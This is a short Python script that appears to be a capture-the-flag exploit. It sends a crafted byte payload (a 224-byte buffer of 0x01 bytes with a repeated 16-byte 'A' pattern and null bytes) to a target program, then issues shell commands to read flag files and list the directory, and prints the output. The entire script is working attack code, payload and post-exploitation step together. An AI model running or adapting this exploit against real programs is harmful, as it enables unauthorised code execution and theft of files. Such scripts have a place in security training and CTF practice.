import sys,os,time,select
P=b"A"*16
d=bytearray(b"\x01"*224); d[0:16]=P; d[16]=0
d+=P+b"\x00"
o=sys.stdout.buffer
o.write(bytes(d)+b"\n"); o.flush()
time.sleep(1)
o.write(b"cat /flag* flag* 2>&1; ls; exit\n"); o.flush()
sys.stderr.write(sys.stdin.buffer.read().decode(errors="replace")+"\n")
